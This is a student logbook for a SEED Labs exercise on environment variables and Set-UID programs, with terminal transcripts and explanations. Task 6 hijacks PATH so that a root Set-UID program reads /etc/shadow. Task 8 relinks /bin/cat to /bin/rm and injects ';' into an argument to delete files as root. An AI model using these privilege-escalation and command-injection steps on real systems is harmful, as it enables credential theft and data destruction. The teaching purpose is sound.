# Logbook 4 - Environment Variable and `SetUID`

## Task 1 - Manipulating Environment Variables

```bash
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ export EXAMPLE="hello world"
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ printenv EXAMPLE
hello world
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ unset EXAMPLE
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ printenv EXAMPLE
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
seed:x:1000:1000:SEED,,,:/home/seed:/bin/bash
```

With this, we have verified that the `bash` command `export` sets environment
variables and the command `unset` unsets environment variables.

## Task 2 - Passing Environment Variables from Parent Process to Child Process

```bash
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc myprintenv_child.c -o myprintenv_child
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc myprintenv_parent.c -o myprintenv_parent
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./myprintenv_child > child_env.txt
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./myprintenv_parent > parent_env.txt
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ diff child_env.txt parent_env.txt
49c49
< _=./myprintenv_child
---
> _=./myprintenv_parent
```

Since the only difference between the 2 files generated is the name itself, we
can assert that child processes inherit environment variables from parent
processes.

## Task 3 - Environment Variables and `execve()`

Before adding the `environ` it does not print anything.

```bash
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc myenv.c
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./myenv
```

After changing the invocation of `execve()` to include `environ`:

```bash
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc myenv.c -o myenv
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./myenv
SHELL=/bin/bash
...
```

The command `execve()` executes a program by overwritten the current process
memory. This command never returns.

When running `execve()` with the `envp` argument as `NULL`, the current running
process is totally overwritten with the environmental variables being cleaned.
To ensure that the environment variables are passed to the process, we need to
pass the `environ` array as the `envp` parameter.

## Task 4 - Environment Variables and `system()`

```bash
[10/13/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./myenv > myenv.txt
[10/13/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./system_env > system_env.txt
[10/13/25]seed@VM:~/.../Environment_Variable_and_SetUID$ diff <(sort myenv.txt) <(sort system_env.txt)
24d23
< _=./myenv
34a34
> _=./system_env
...
```

The only difference between the parent and child process environments when using `system("/usr/bin/env")` is the order of the variable entries. This happens because the `system()` function internally calls `/bin/sh` using `execl()`, which passes the current process's environment variables to the shell. As a result, the environment seen by the shell is almost identical to the parent process, except for minor changes such as the order of variables. This demonstrates that `system()` preserves the environment context when launching new programs, unlike `execve()` with a `NULL` environment.

## Task 5 - Environment Variable and Set-UID Programs

```bash
[10/14/25]seed@VM:~$ cat txt
[10/14/25]seed@VM:~/.../foo$ ./foo > myfoo.txt
[10/14/25]seed@VM:~/.../foo$ sudo chown root foo
[10/14/25]seed@VM:~/.../foo$ sudo chmod 4755 foo
[10/14/25]seed@VM:~/.../foo$ export path="/bin:/usr/bin"
[10/14/25]seed@VM:~/.../foo$ export LD_LIBRARY_PATH="/home/seed"
[10/14/25]seed@VM:~/.../foo$ export WHATEVER="anything"
[10/14/25]seed@VM:~/.../foo$ ./foo > rootfoo.txt
[10/14/25]seed@VM:~/.../foo$ diff myfoo.txt rootfoo.txt
7a8
> WHATEVER=anything
16a18
> path=/bin:/usr/bin
```

Set-UID programs inherit most environment variables from the user's shell, including custom ones and `PATH`. However, for security reasons, variables like `LD_LIBRARY_PATH` are usually ignored by the system when running Set-UID programs. This prevents users from influencing which libraries are loaded by privileged programs, reducing the risk of attacks. Other environment variables, though, can still affect program behavior and should be handled carefully in Set-UID code.

## Task 6 - The PATH Environment Variable and Set-UID Programs

```bash
[10/14/25]seed@VM:~$ cat txt
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc vulnls.c -o vulnls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ sudo chown root vulnls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ sudo chmod 4755 vulnls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ echo -e '#!/bin/sh\necho "Dangerous code!!!"' > /home/seed/ls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ chmod +x /home/seed/ls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ export PATH="/home/seed:$PATH"
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ls
Dangerous code!!!
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./vulnls
Dangerous code!!!
```

By placing a malicious `ls` script in `/home/seed` and modifying `PATH`, the Set-UID program executes the user's script instead of the real `/bin/ls`. However, due to security features in Ubuntu (such as privilege dropping in `/bin/dash`), the script runs with the user's privileges, not root.

```bash
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ echo -e '#!/bin/sh\ncat /etc/shadow' > /home/seed/ls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ chmod +x /home/seed/ls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./vulnls
cat: /etc/shadow: Permission denied
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ sudo ln -sf /bin/zsh /bin/sh
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./vulnls
root:!:18590:0:99999:7:::
daemon:*:18474:0:99999:7:::
...
```

When the malicious script tries to access a root-only file, it fails due to insufficient permissions. After switching `/bin/sh` to `zsh` (which does not drop privileges), the script runs as root and can access restricted files.

## Task 8 - Invoking External Programs Using `system()` versus `execve()`

```bash
[10/15/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc -Wall catall.c -o catall
[10/15/25]seed@VM:~/.../Environment_Variable_and_SetUID$ sudo chown root catall
[10/15/25]seed@VM:~/.../Environment_Variable_and_SetUID$ sudo chmod 4755 catall
```

After compiling and making this program Set-UID, it uses `system()` to run `/bin/cat` on a user-supplied filename. Because `system()` invokes a shell, the command can be manipulated in several ways.

### Symbolic Linking

One attack is to change the behavior of the program by replacing `/bin/cat` with another executable, such as `/bin/rm`. If you have sufficient permissions, you can relink `/bin/cat` to `/bin/rm`:

```bash
[10/15/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ls foo
foo  foo.c  myfoo.txt  rootfoo.txt
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ sudo ln -sf /bin/zsh /bin/sh
[10/15/25]seed@VM:~/.../Environment_Variable_and_SetUID$ sudo ln -sf /bin/rm /bin/cat
[10/15/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./catall foo/foo.c
[10/15/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ls foo
foo  myfoo.txt  rootfoo.txt
```

Here, instead of displaying the file, the program deletes it. This demonstrates how using `system()` in Set-UID programs can be dangerous if the command string is not strictly controlled.

### Character Injecting

Another attack does not require `sudo` privileges. By injecting shell metacharacters into the filename argument, an attacker can execute arbitrary commands:

```bash
[10/15/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./catall "bar ; /bin/rm foo/foo"
/bin/cat: bar: No such file or directory
/bin/rm: remove write-protected regular file 'foo/foo'? yes
[10/15/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ls foo
myfoo.txt  rootfoo.txt
```

Here, the filename argument contains a semicolon (`;`), which is interpreted by the shell as a command separator. The shell first tries to run `/bin/cat bar` (which fails because this file does not exist), then immediately runs `/bin/rm foo/foo`, deleting the file as root. This demonstrates how unsanitized input to `system()` can be exploited for command injection.
